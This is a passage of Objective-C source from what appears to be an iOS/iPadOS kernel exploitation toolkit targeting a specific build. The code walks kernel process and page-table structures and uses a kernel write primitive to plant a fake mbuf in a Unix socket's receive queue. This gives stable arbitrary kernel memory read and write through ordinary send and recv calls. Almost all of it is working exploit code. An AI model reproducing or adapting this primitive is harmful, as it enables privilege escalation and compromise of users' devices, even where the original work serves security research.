    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"observed buffer write shadow is too large"
                         code:89 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    if (wordCount > kBulkReadWindowLimit - _bulkReadWindowCount) {
        return [self fail:@"observed buffer snapshot exceeds session budget"
                         code:89 error:error];
    }

    uint64_t operationStart = mach_absolute_time();
    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    if (![self bulkReadAtAddress:shadowStart output:original.mutableBytes
                            size:shadowLength error:error]) {
        return NO;
    }
    [desired setData:original];
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    const uint64_t *originalWords = original.bytes;
    const uint64_t *desiredWords = desired.bytes;
    NSUInteger changedCount = 0;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] != desiredWords[index]) ++changedCount;
    }
    NSUInteger reserve = 0;
    if (__builtin_mul_overflow(changedCount, (NSUInteger)2, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        reserve > kBulkReadWindowLimit - _bulkReadWindowCount) {
        return [self fail:@"observed buffer verification exceeds session budget"
                         code:89 error:error];
    }

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] == desiredWords[index]) continue;
        [attempted addIndex:index];
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self observedWrite64AtAddress:wordAddress
                                      value:desiredWords[index]
                                      error:&operationError]) {
            operationOK = NO;
            break;
        }
    }

    NSMutableData *verification = nil;
    if (operationOK) {
        verification = [NSMutableData dataWithLength:shadowLength];
        operationOK = [self bulkReadAtAddress:shadowStart
                                       output:verification.mutableBytes
                                         size:shadowLength
                                        error:&operationError] &&
            [verification isEqualToData:desired];
        if (!operationOK && !operationError) {
            operationError = [NSError errorWithDomain:KRWErrorDomain code:89
                userInfo:@{NSLocalizedDescriptionKey:
                    @"observed buffer verification mismatch"}];
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            if (![self observedWrite64AtAddress:wordAddress
                                          value:originalWords[index]
                                          error:&oneError]) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        NSMutableData *rolledBackBytes =
            [NSMutableData dataWithLength:shadowLength];
        BOOL rollbackRead = [self bulkReadAtAddress:shadowStart
                                             output:rolledBackBytes.mutableBytes
                                               size:shadowLength
                                              error:&rollbackError];
        rolledBack = rolledBack && rollbackRead &&
            [rolledBackBytes isEqualToData:original];
        return [self fail:[NSString stringWithFormat:
            @"observed buffer write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"PASS" : @"FAIL",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:89 error:error];
    }

    [self emit:[NSString stringWithFormat:
        @"KBULK BUFFER_WRITE address=%@ size=0x%zx envelope=%@+0x%zx qwords=%lu changed=%lu verified=1 elapsed_ms=%llu",
        Hex64(address), size, Hex64(shadowStart), shadowLength,
        (unsigned long)wordCount, (unsigned long)changedCount,
        ElapsedMilliseconds(operationStart)]];
    return YES;
}

- (BOOL)supportsStableSocketCarrier {
    return SocketTargetForProfile(_profile) != NULL;
}

- (BOOL)isStableSocketCarrierActive {
    return _socketCarrierActive && _socketCarrierANEStopped &&
        !_socketCarrierFaulted && !_socketCarrierQueueRestored;
}

- (BOOL)openStableSocketCarrierWithError:(NSError **)error {
    if (_socketCarrierActive) {
        if (_socketCarrierQueueRestored) {
            return [self fail:@"socket carrier cleanup is incomplete"
                             code:89 error:error];
        }
        return YES;
    }
    return [self runSocketMbufProbeKeepingCarrier:YES error:error];
}

- (void)markStableSocketCarrierANEStopped {
    _socketCarrierANEStopped = _socketCarrierActive;
}

- (BOOL)runSocketMbufProbeKeepingCarrier:(BOOL)keepCarrier
                                  error:(NSError **)error {
    const KRWSocketTarget *target = SocketTargetForProfile(_profile);
    if (!self.ready || !target) {
        return [self fail:@"socket carrier requires an exact 24B156 target"
                         code:89 error:error];
    }

    // ANE setup issues many model loads per eight-byte kernel read. Keep
    // their ordered journal and trace in memory during a read, then sync
    // both after that read finishes and its relay has been restored.
    _bootstrapBufferedLogging = YES;
    [_transport beginBatchedJournal];
    [_transport setStopReadRetriesAfterObservedStore:YES];

    const uint64_t pageMask = kKernelPageSize - 1;
    const uint64_t tableMask = UINT64_C(0x0000ffffffffc000);
    const unsigned shifts[3] = {36, 25, 14};
    const uint64_t originalMarker = UINT64_C(0x4d4255464f524947);
    const uint64_t changedMarker = UINT64_C(0x4d4255464348414e);
    void *page = MAP_FAILED;
    BOOL locked = NO, passed = NO, queueRestored = NO;
    BOOL selfRestored = NO;
    BOOL scratchSaved = NO, scratchNeedsRestore = NO;
    BOOL scratchRestored = NO;
    int fds[2] = {-1, -1};
    uint64_t pageAlias = 0, pagePhysical = 0, selfProc = 0;
    uint64_t socketAddress = 0, savedQueue[6] = {0};
    uint64_t scratchAddress = 0, scratchBaseline = 0;
    unsigned setupWrites = 0;
    __block NSString *failure = nil;
    __block NSError *operationError = nil;
    __block NSUInteger reads = 0;
    BOOL (^readWord)(uint64_t, uint64_t *, NSString *) =
        ^BOOL(uint64_t address, uint64_t *value, NSString *label) {
            if (reads >= 64) {
                failure = @"socket carrier setup reached its 64-read limit";
                return NO;
            }
            if (![self read64AtAddress:address value:value
                                 error:&operationError]) {
                failure = [NSString stringWithFormat:@"%@ read failed: %@",
                    label, operationError.localizedDescription ?: @"unknown"];
                return NO;
            }
            ++reads;
            [_transport checkpointBatchedJournal];
            [self flushTranscriptDurably];
            return YES;
        };
    BOOL (^readPointer)(uint64_t, uint64_t *, NSString *) =
        ^BOOL(uint64_t address, uint64_t *value, NSString *label) {
            uint64_t raw = 0;
            if (!readWord(address, &raw, label)) return NO;
            *value = SocketPreflightPointer(raw);
            if (!IsSocketPreflightPointer(*value)) {
                failure = [NSString stringWithFormat:
                    @"%@ is not a kernel pointer: %@", label, Hex64(raw)];
                return NO;
            }
            return YES;
        };

    @try {
        do {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, fds) != 0) {
                failure = [NSString stringWithFormat:
                    @"Unix socket pair failed: %s", strerror(errno)];
                break;
            }
            uint8_t emptyByte = 0;
            if (recv(fds[1], &emptyByte, 1, MSG_DONTWAIT) != -1 ||
                (errno != EAGAIN && errno != EWOULDBLOCK)) {
                failure = @"new Unix receive queue is not empty";
                break;
            }
            int lowWater = 0, highWater = 0;
            // XNU initializes the receive memory limit to eight times the
            // byte limit on this build. The read-only target preflight saw
            // 65,536 and 8,192 bytes, respectively. iPadOS denies the
            // matching sysctl read to this app.
            const int wasteFactor = 8;
            socklen_t lowWaterSize = sizeof(lowWater);
            socklen_t highWaterSize = sizeof(highWater);
            int lowStatus = getsockopt(fds[1], SOL_SOCKET, SO_RCVLOWAT,
                                       &lowWater, &lowWaterSize);
            int lowErrno = errno;
            int highStatus = getsockopt(fds[1], SOL_SOCKET, SO_RCVBUF,
                                        &highWater, &highWaterSize);
            int highErrno = errno;
            if (lowStatus || highStatus ||
                lowWaterSize != sizeof(lowWater) ||
                highWaterSize != sizeof(highWater) ||
                lowWater != 1 || highWater < 64 ||
                highWater > 0x100000 ||
                highWater > INT32_MAX / wasteFactor) {
                failure = [NSString stringWithFormat:
                    @"receive limits low=%d/%d errno=%d size=%u high=%d/%d errno=%d size=%u",
                    lowStatus, lowWater, lowErrno, lowWaterSize,
                    highStatus, highWater, highErrno, highWaterSize];
                break;
            }
            savedQueue[0] = (uint64_t)(uint32_t)highWater << 32;
            savedQueue[1] =
                (uint64_t)(uint32_t)(highWater * wasteFactor) << 32;
            savedQueue[2] = (uint64_t)(uint32_t)lowWater << 32;

            page = mmap(NULL, kKernelPageSize, PROT_READ | PROT_WRITE,
                        MAP_ANON | MAP_PRIVATE, -1, 0);
            if (page == MAP_FAILED || ((uintptr_t)page & pageMask)) {
                failure = @"socket carrier could not allocate an aligned page";
                break;
            }
            if (mlock(page, kKernelPageSize) != 0) {
                failure = [NSString stringWithFormat:
                    @"socket carrier could not lock its page: %s",
                    strerror(errno)];
                break;
            }
            locked = YES;
            memset(page, 0, kKernelPageSize);
            uint64_t *marker = (uint64_t *)((uint8_t *)page + 0x300);
            *marker = originalMarker;

            // The app chooses one locked 16 KiB page. The kernel owns its
            // page table. Walk three entries and accept a physical-aperture
            // alias only if the app's marker reads back from that address.
            uint64_t descriptor = 0;
            if (!readWord(target->pidHashDescriptor + self.slide,
                          &descriptor, @"process hash descriptor")) break;
            unsigned shift = (unsigned)((descriptor >> 48) & 0xff);
            if (shift < 32 || shift > 63) {
                failure = @"process hash descriptor has an invalid shift";
                break;
            }
            uint64_t mask = UINT64_MAX >> shift;
            uint64_t hashTable =
                descriptor | UINT64_C(0x00ff000000000000);
            uint64_t index = SocketPIDHash((uint32_t)getpid()) & mask;
            if (mask < 7 || mask > UINT32_MAX ||
                (mask & (mask + 1)) != 0 ||
                !IsSocketPreflightPointer(hashTable) ||
                (hashTable & 7) != 0 ||
                index + 5 > mask) {
                failure = @"process hash bucket is outside its guarded table";
                break;
            }
            uint64_t rawLink = 0;
            if (!readWord(hashTable + index * 8, &rawLink,
                          @"process hash bucket")) break;
            for (unsigned depth = 0; depth < 16 && rawLink; ++depth) {
                uint64_t link = SocketPreflightPointer(rawLink);
                uint64_t pidWord = 0;
                if (!IsSocketPreflightPointer(link) ||
                    (link & 7) != 0 || link < 0xa0 ||
                    !readWord(link - 0x40, &pidWord,
                              @"process hash PID")) break;
                if ((uint32_t)pidWord == (uint32_t)getpid()) {
                    selfProc = link - 0xa0;
                    break;
                }
                if (!readWord(link, &rawLink,
                              @"process hash collision link")) break;
            }
            if (!selfProc) {
                failure = failure ?: @"app PID is absent from its process hash bucket";
                break;
            }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            uint64_t rootVA = 0, rootPA = 0;
            if (!readPointer(selfProc + 0x18, &procRO,
                             @"process read-only data") ||
                !readPointer(procRO + 0x8, &task, @"app task") ||
                !readPointer(task + 0x28, &map, @"app map") ||
                !readPointer(map + 0x58, &pmap, @"app pmap") ||
                !readWord(pmap, &rootVA, @"app page-table root") ||
                !readWord(pmap + 8, &rootPA,
                          @"app physical page-table root")) break;
            rootVA = SocketPreflightPointer(rootVA);
            if (!IsSocketPreflightPointer(rootVA) || !rootPA ||
                (rootVA & pageMask) != (rootPA & pageMask)) {
                failure = @"app page-table root has an invalid aperture offset";
                break;
            }
            uint64_t paptTable = 0;
            if (!readPointer(target->apertureTablePointer + self.slide,
                             &paptTable, @"physical-aperture table")) break;
            KRWPAPTRange rangeStorage[16] = {0};
            KRWPAPTRange *rangeCache = rangeStorage;
            __block BOOL rangeCountKnown = NO;
            __block unsigned rangeCount = 0;

            // The app supplies its page address. Each page-table entry
            // supplies a 16 KiB physical page base. Each live range gives
            // a physical start, a virtual start, and a count of 16 KiB
            // pages. Use a range only when start <= page < start + count
            // * 16 KiB, the arithmetic fits, and the mapped kernel span is
            // valid. Scan at most 16 ranges, starting with the first range.
            // Never read a candidate alias before these checks.
            NSInteger (^tryRange)(unsigned, uint64_t, uint64_t *) =
                ^NSInteger(unsigned rangeIndex, uint64_t physical,
                           uint64_t *alias) {
                KRWPAPTRange *range = &rangeCache[rangeIndex];
                uint64_t entry = 0, lastField = 0;
                if (__builtin_add_overflow(paptTable,
                        (uint64_t)rangeIndex * 24, &entry) ||
                    __builtin_add_overflow(entry, 16, &lastField) ||
                    !IsSocketPreflightPointer(entry) ||
                    !IsSocketPreflightPointer(lastField)) {
                    failure = @"physical-aperture table entry is invalid";
                    return -1;
                }
                if (!range->boundsLoaded) {
                    uint64_t countWord = 0;
                    if (!readWord(entry, &range->physicalStart,
                                  @"physical-aperture range start") ||
                        !readWord(lastField, &countWord,
                                  @"physical-aperture page count")) return -1;
                    if (countWord > UINT32_MAX) {
                        failure = @"physical-aperture page count does not fit";
                        return -1;
                    }
                    range->pageCount = (uint32_t)countWord;
                    range->boundsLoaded = YES;
                }
                uint64_t span = 0, physicalEnd = 0;
                if (!range->physicalStart ||
                    (range->physicalStart & pageMask) != 0 ||
                    range->pageCount == 0 ||
                    range->pageCount > 0x100000 ||
                    __builtin_mul_overflow(range->pageCount,
                                           kKernelPageSize, &span) ||
                    __builtin_add_overflow(range->physicalStart, span,
                                           &physicalEnd)) {
                    failure = @"physical-aperture range bounds are invalid";
                    return -1;
                }
                if (physical < range->physicalStart ||
                    physical >= physicalEnd) return 0;
                if (!range->virtualLoaded) {
                    if (!readPointer(entry + 8, &range->virtualStart,
                                     @"physical-aperture mapped start"))
                        return -1;
                    range->virtualLoaded = YES;
                }
                uint64_t mapped = 0, virtualEnd = 0;
                if ((range->virtualStart & pageMask) != 0 ||
                    __builtin_add_overflow(range->virtualStart, span,
                                           &virtualEnd) ||
                    __builtin_add_overflow(range->virtualStart,
                            physical - range->physicalStart, &mapped) ||
                    !IsSocketPreflightPointer(mapped) ||
                    !IsSocketPreflightPointer(virtualEnd - 1)) {
                    failure = @"physical-aperture mapped range is invalid";
                    return -1;
                }
                *alias = mapped;
                [self emit:[NSString stringWithFormat:
                    @"SOCKET_PAPT_MATCH range=%u physical=%@ alias=%@ pages=%llu",
                    rangeIndex, Hex64(physical), Hex64(mapped),
                    (unsigned long long)range->pageCount]];
                return 1;
            };
            BOOL (^mapPhysical)(uint64_t, uint64_t *) =
                ^BOOL(uint64_t physical, uint64_t *alias) {
                if (!physical || (physical & pageMask) != 0) {
                    failure = @"physical-aperture target is not a 16 KiB page";
                    return NO;
                }
                NSInteger found = tryRange(0, physical, alias);
                if (found != 0) return found > 0;
                if (!rangeCountKnown) {
                    uint64_t countPointer = 0, countWord = 0;
                    if (!readPointer(
                            target->apertureCountPointer + self.slide,
                            &countPointer, @"physical-aperture range count") ||
                        !readWord(countPointer, &countWord,
                                  @"physical-aperture live range count"))
                        return NO;
                    if (countWord == 0 || countWord > 16) {
                        failure = @"physical-aperture range count is invalid";
                        return NO;
                    }
                    rangeCount = (unsigned)countWord;
                    rangeCountKnown = YES;
                }
                for (unsigned rangeIndex = 1;
                     rangeIndex < rangeCount; ++rangeIndex) {
                    found = tryRange(rangeIndex, physical, alias);
                    if (found != 0) return found > 0;
                }
                failure = @"physical page is absent from aperture ranges";
                return NO;
            };

            uint64_t table = rootVA, tablePhysical[3] = {rootPA, 0, 0};
            uint64_t leaf = 0;
            for (unsigned level = 0; level < 3; ++level) {
                uint64_t index = ((uintptr_t)page >> shifts[level]) & 0x7ff;
                if (!readWord(table + index * 8, &leaf,
                              @"app page-table entry")) break;
                if ((leaf & 3) != 3) {
                    failure = @"app page-table entry is invalid";
                    break;
                }
                if (level < 2) {
                    tablePhysical[level + 1] = leaf & tableMask;
                    if (!mapPhysical(tablePhysical[level + 1], &table)) {
                        failure = failure ?:
                            @"app child page table is not mapped";
                        break;
                    }
                }
            }
            if (failure) break;
            pagePhysical = leaf & tableMask;
            if (!mapPhysical(pagePhysical, &pageAlias)) break;
            uint64_t observed = 0;
            if (!readWord(pageAlias + 0x300, &observed,
                          @"shared-page marker") ||
                observed != originalMarker) {
                failure = failure ?: @"shared-page alias marker did not match";
                break;
            }

            uint64_t fileTable = 0, fileproc = 0, fileglob = 0;
            uint64_t slot = 0;
            if (!readPointer(selfProc + 0xf8, &fileTable,
                             @"process file table") ||
                __builtin_mul_overflow((uint64_t)fds[1], 8ULL, &slot) ||
                __builtin_add_overflow(fileTable, slot, &slot) ||
                !readPointer(slot, &fileproc, @"receive fileproc") ||
                !readPointer(fileproc + 0x10, &fileglob,
                             @"receive fileglob") ||
                !readPointer(fileglob + 0x38, &socketAddress,
                             @"receive socket")) {
                failure = failure ?: @"receive descriptor chain is invalid";
                break;
            }

            // The new socket has zero queued bytes, control bytes, and
            // buffer links. Its limits were read before the ANE setup.
            uint64_t flagsAndIdeal = 0, socketDebug = 0;
            if (!readWord(socketAddress + 0xf0, &flagsAndIdeal,
                          @"receive buffer flags") ||
                !readWord(target->socketDebug + self.slide,
                          &socketDebug, @"socket debug setting")) break;
            if ((uint32_t)socketDebug != 0 ||
                ((uint32_t)flagsAndIdeal & 0x104) != 0x104 ||
                ((uint32_t)flagsAndIdeal & 0x1000) != 0) {
                failure = @"receive queue cannot use message compression";
                break;
            }

            KRWSocketMessageHeader *message =
                (KRWSocketMessageHeader *)((uint8_t *)page + 0x100);
            message->data = socketAddress + 0x70;
            message->length = 0;
            message->type = 1;       // MT_DATA: ordinary socket payload.
            message->flags = 1;      // M_EXT: data has a separate extent.
            message->extentData = socketAddress + 0x70;
            message->extentSize = sizeof(savedQueue);
            message->extentReference = pageAlias + 0x200;
            __sync_synchronize();

            // ANE changes only the tail pointer. The kernel's next socket
            // send copies 48 app-supplied bytes through that tail. The copy
            // sets the count, first buffer, tail, and last-record link in
            // one operation before this thread calls receive.
            setupWrites |= 1U << 4;
            if (![self write64MaxAtAddress:socketAddress + 0x90
                                   value:pageAlias + 0x100
                                   error:&operationError]) {
                failure = [NSString stringWithFormat:
                    @"receive tail install failed: %@",
                    operationError.localizedDescription ?: @"unknown"];
                break;
            }
            uint64_t installQueue[6];
            memcpy(installQueue, savedQueue, sizeof(installQueue));
            for (unsigned link = 3; link < 6; ++link)
                installQueue[link] = pageAlias + 0x100;
            setupWrites = 0x3f;
            if (send(fds[0], installQueue, sizeof(installQueue),
                     MSG_DONTWAIT) != sizeof(installQueue)) {
                failure = @"socket did not install the complete receive queue";
                break;
            }
            // The first send leaves 48 queued bytes and a 48-byte message.
            // A second send uses the carrier to set the byte count to eight.
            // The kernel adds eight after it copies this count word.
            message->length = 0;
            message->extentSize = 8;
            __sync_synchronize();
            if (send(fds[0], &savedQueue[0], 8, MSG_DONTWAIT) != 8) {
                failure = @"socket did not set its eight-byte receive count";
                break;
            }
            message->data = pageAlias + 0x300;
            message->extentData = pageAlias + 0x300;
            message->length = 8;
            __sync_synchronize();
            [self emit:[NSString stringWithFormat:
                @"SOCKET_MBUF_APP_PAGE installed socket=%@ alias=%@ reads=%lu",
                Hex64(socketAddress), Hex64(pageAlias), (unsigned long)reads]];

            uint64_t value = 0;
            if (recv(fds[1], &value, sizeof(value),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(value) ||
                value != originalMarker) {
                failure = [NSString stringWithFormat:
                    @"socket carrier read failed errno=%d value=%@",
                    errno, Hex64(value)];
                break;
            }
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &changedMarker, sizeof(changedMarker), 0) !=
                    sizeof(changedMarker) || *marker != changedMarker) {
                failure = @"socket carrier did not write the app page";
                break;
            }
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &originalMarker, sizeof(originalMarker), 0) !=
                    sizeof(originalMarker) || *marker != originalMarker) {
                failure = @"socket carrier did not restore the app page";
                break;
            }
            message->length = 8;
            __sync_synchronize();

            // The app cannot address this kernel scratch cell directly.
            // Its 64-byte reserved span is inside the profile's writable
            // scratch window. The socket reads and later restores exactly
            // the first eight bytes without another ANE call.
            scratchAddress = self.reversibleScratchBase;
            if (!scratchAddress || self.reversibleScratchSize !=
                    kKernelDataProofSpan ||
                !IsCanonicalKernelAddress(scratchAddress) ||
                (scratchAddress & 7) != 0) {
                failure = @"reversible kernel scratch cell is unavailable";
                break;
            }
            message->data = scratchAddress;
            message->extentData = scratchAddress;
            message->extentSize = 8;
            message->length = 8;
            __sync_synchronize();
            if (recv(fds[1], &scratchBaseline, sizeof(scratchBaseline),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(scratchBaseline)) {
                failure = @"socket carrier did not read kernel scratch";
                break;
            }
            scratchSaved = YES;
            uint64_t scratchChanged =
                scratchBaseline ^ UINT64_C(0x0101010101010101);
            scratchNeedsRestore = YES;
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &scratchChanged, sizeof(scratchChanged),
                     MSG_DONTWAIT) != sizeof(scratchChanged)) {
                failure = @"socket carrier did not write kernel scratch";
                break;
            }
            message->length = 8;
            __sync_synchronize();
            value = 0;
            if (recv(fds[1], &value, sizeof(value),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(value) ||
                value != scratchChanged) {
                failure = @"socket carrier kernel write did not read back";
                break;
            }
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &scratchBaseline, sizeof(scratchBaseline),
                     MSG_DONTWAIT) != sizeof(scratchBaseline)) {
                failure = @"socket carrier did not restore kernel scratch";
                break;
            }
            message->length = 8;
            __sync_synchronize();
            value = 0;
            if (recv(fds[1], &value, sizeof(value),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(value) ||
                value != scratchBaseline) {
                failure = @"socket carrier kernel restore did not read back";
                break;
            }
            scratchNeedsRestore = NO;
            scratchRestored = YES;
            if (keepCarrier) {
                // Socket writes raise the receive byte count. Before the
                // public API starts, use the carrier to return it to eight
                // bytes so the paired sender keeps its original capacity.
                message->data = socketAddress + 0x70;
                message->extentData = socketAddress + 0x70;
                message->extentSize = 8;
                message->length = 0;
                __sync_synchronize();
                if (send(fds[0], &savedQueue[0], 8, MSG_DONTWAIT) != 8) {
                    failure = @"socket carrier count normalization failed";
                    break;
                }
                message->data = pageAlias + 0x300;
                message->extentData = pageAlias + 0x300;
                message->length = 8;
                __sync_synchronize();
                value = 0;
                if (recv(fds[1], &value, 8, MSG_PEEK | MSG_DONTWAIT) != 8 ||
                    value != originalMarker) {
                    failure = @"socket carrier normalization read failed";
                    break;
                }
            }
            passed = YES;
        } while (0);
    } @finally {
        if (scratchNeedsRestore && scratchSaved &&
            setupWrites == 0x3f && page != MAP_FAILED &&
            fds[0] >= 0 && fds[1] >= 0) {
            KRWSocketMessageHeader *message =
                (KRWSocketMessageHeader *)((uint8_t *)page + 0x100);
            message->data = scratchAddress;
            message->extentData = scratchAddress;
            message->extentSize = 8;
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &scratchBaseline, 8, MSG_DONTWAIT) == 8) {
                message->length = 8;
                __sync_synchronize();
                uint64_t observedScratch = 0;
                scratchRestored = recv(fds[1], &observedScratch, 8,
                    MSG_PEEK | MSG_DONTWAIT) == 8 &&
                    observedScratch == scratchBaseline;
                scratchNeedsRestore = !scratchRestored;
            }
        }
        if (scratchNeedsRestore) {
            [self emit:@"SOCKET_MBUF_KERNEL_SCRATCH restore_failed"];
        }
        if (keepCarrier && passed && scratchRestored &&
            !scratchNeedsRestore) {
            _socketCarrierPage = page;
            _socketCarrierFDs[0] = fds[0];
            _socketCarrierFDs[1] = fds[1];
            _socketCarrierAlias = pageAlias;
            _socketCarrierSocket = socketAddress;
            memcpy(_socketCarrierSavedQueue, savedQueue, sizeof(savedQueue));
            _socketCarrierActive = YES;
        } else {
        // This final short send is the proposed ANE-free teardown. Its
        // destination spans the queue byte count, limits, and three links.
        // Writing -48 as the byte count makes sbcompress's later +48 update
        // return the count to zero. No fake message may remain at close.
        if (setupWrites == 0x3f &&
            page != MAP_FAILED && fds[0] >= 0 && fds[1] >= 0) {
            KRWSocketMessageHeader *message =
                (KRWSocketMessageHeader *)((uint8_t *)page + 0x100);
            uint64_t finalQueue[6];
            memcpy(finalQueue, savedQueue, sizeof(finalQueue));
            finalQueue[0] = (savedQueue[0] & UINT64_C(0xffffffff00000000)) |
                (uint32_t)(0U - (uint32_t)sizeof(finalQueue));
            message->data = socketAddress + 0x70;
            message->extentData = socketAddress + 0x70;
            message->extentSize = sizeof(finalQueue);
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], finalQueue, sizeof(finalQueue), 0) ==
                    sizeof(finalQueue)) {
                uint8_t unused = 0;
                ssize_t drained = recv(fds[1], &unused, 1, MSG_DONTWAIT);
                queueRestored = drained == -1 &&
                    (errno == EAGAIN || errno == EWOULDBLOCK);
                selfRestored = queueRestored;
            }
        }
        if (!queueRestored && setupWrites) {
            // Development fallback. ANE is still active in this diagnostic.
            // Restore every installed field before either file descriptor
            // closes or the app frees its shared page.
            BOOL repaired = YES;
            for (unsigned index = 0; index < 6; ++index) {
                if (!(setupWrites & (1U << index))) continue;
                NSError *repairError = nil;
                BOOL wrote = index >= 3 && savedQueue[index] == 0 ?
                    [self zero64AtAddress:socketAddress + 0x70 + index * 8
                                   error:&repairError] :
                    [self write64ExactAtAddress:
                            socketAddress + 0x70 + index * 8
                                          value:savedQueue[index]
                                          error:&repairError];
                if (!wrote) {
                    repaired = NO;
                    [self emit:[NSString stringWithFormat:
                        @"SOCKET_MBUF_APP_PAGE repair_failed field=%u error=%@",
                        index, repairError.localizedDescription ?: @"unknown"]];
                }
            }
            queueRestored = repaired;
        }
        if (setupWrites == 0 || queueRestored) {
            if (fds[0] >= 0) close(fds[0]);
            if (fds[1] >= 0) close(fds[1]);
            if (page != MAP_FAILED) {
                if (locked) munlock(page, kKernelPageSize);
                munmap(page, kKernelPageSize);
            }
        } else {
            [self emit:@"SOCKET_MBUF_APP_PAGE cleanup_failed retained=1"];
        }
        }
        [_transport setStopReadRetriesAfterObservedStore:NO];
        [_transport endBatchedJournal];
        if (_bootstrapBufferedLogging) {
            _bootstrapBufferedLogging = NO;
            [self flushTranscriptDurably];
        }
    }
    if (keepCarrier) {
        if (!passed || !_socketCarrierActive || !scratchRestored) {
            return [self fail:failure ?: @"stable socket carrier setup failed"
                             code:89 error:error];
        }
        [self emit:[NSString stringWithFormat:
            @"SOCKET_MBUF_CARRIER ACTIVE profile=%s socket=%@ alias=%@ reads_setup=%lu ane_setup_writes=1 kernel_read=1 kernel_write_restore=1 mutex_poisoned=0",
            _profile->identifier, Hex64(socketAddress), Hex64(pageAlias),
            (unsigned long)reads]];
        return YES;
    }
    if (!passed || !selfRestored || !queueRestored ||
        !scratchSaved || !scratchRestored) {
        return [self fail:failure ?: @"socket carrier test or cleanup failed"
                         code:89 error:error];
    }
    [self emit:[NSString stringWithFormat:
        @"SOCKET_MBUF_KERNEL_SCRATCH PASS profile=%s pa=%@ alias=%@ scratch=%@ reads_setup=%lu ane_per_operation=0 read=1 write_restore=1 queue_restored=1 mutex_poisoned=0 fds_closed=2 retained=0",
        _profile->identifier, Hex64(pagePhysical), Hex64(pageAlias),
        Hex64(scratchAddress), (unsigned long)reads]];
    return YES;
}

- (BOOL)socketCarrierReadAtAddress:(uint64_t)address
                           output:(void *)output
                             size:(size_t)size
                            error:(NSError **)error {
    if (!_socketCarrierActive || !_socketCarrierANEStopped ||
        _socketCarrierFaulted || _socketCarrierQueueRestored ||
        !output || size == 0) {
        return [self fail:@"stable socket read has no ready carrier"
                         code:90 error:error];
    }
    uint64_t end = 0;
    if (!IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !IsCanonicalKernelAddress(end)) {
        return [self fail:@"stable socket read range is invalid"
                         code:90 error:error];
    }
    KRWSocketMessageHeader *message =
        (KRWSocketMessageHeader *)((uint8_t *)_socketCarrierPage + 0x100);
    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining) {
        // The caller supplies a mapped kernel range. One receive copies at
        // most eight bytes and never crosses its 16 KiB page boundary.
        size_t pageLeft = kKernelPageSize - (cursor & (kKernelPageSize - 1));
        size_t amount = MIN(remaining, MIN((size_t)8, pageLeft));
        message->data = cursor;
        message->extentData = cursor;
        message->extentSize = (uint32_t)amount;
        message->length = (int32_t)amount;
        __sync_synchronize();
        ssize_t copied = recv(_socketCarrierFDs[1], destination, amount,
                              MSG_PEEK | MSG_DONTWAIT);
        if (copied != (ssize_t)amount) {
            return [self fail:[NSString stringWithFormat:
                @"stable socket read copied %zd of %zu bytes at %@ errno=%d",
                copied, amount, Hex64(cursor), errno] code:90 error:error];
        }
        ++_socketCarrierReadCalls;
        cursor += amount;
        destination += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)socketCarrierStoreChunkAtAddress:(uint64_t)address
                                   input:(const void *)input
                                    size:(size_t)size
                                   error:(NSError **)error {
    if (!_socketCarrierActive || !input || size == 0 || size > 8) {
        return [self fail:@"stable socket store has an invalid chunk"
                         code:91 error:error];
    }
    KRWSocketMessageHeader *message =
        (KRWSocketMessageHeader *)((uint8_t *)_socketCarrierPage + 0x100);
    message->data = address;
    message->extentData = address;
    message->extentSize = (uint32_t)size;
    message->length = 0;
    __sync_synchronize();
    ssize_t written = send(_socketCarrierFDs[0], input, size, MSG_DONTWAIT);

    // A successful append raises the receive byte count. Copying the saved
    // high-water word back into the queue and letting the kernel add eight
    // keeps the byte count at eight for the next operation.
    message->data = _socketCarrierSocket + 0x70;
    message->extentData = _socketCarrierSocket + 0x70;
    message->extentSize = 8;
    message->length = 0;
    __sync_synchronize();
    ssize_t normalized = send(_socketCarrierFDs[0],
        &_socketCarrierSavedQueue[0], 8, MSG_DONTWAIT);
    if (written != (ssize_t)size || normalized != 8) {
        return [self fail:[NSString stringWithFormat:
            @"stable socket store copied %zd of %zu bytes, count reset %zd of 8 at %@ errno=%d",
            written, size, normalized, Hex64(address), errno]
                         code:91 error:error];
    }
    ++_socketCarrierWriteCalls;
    return YES;
}

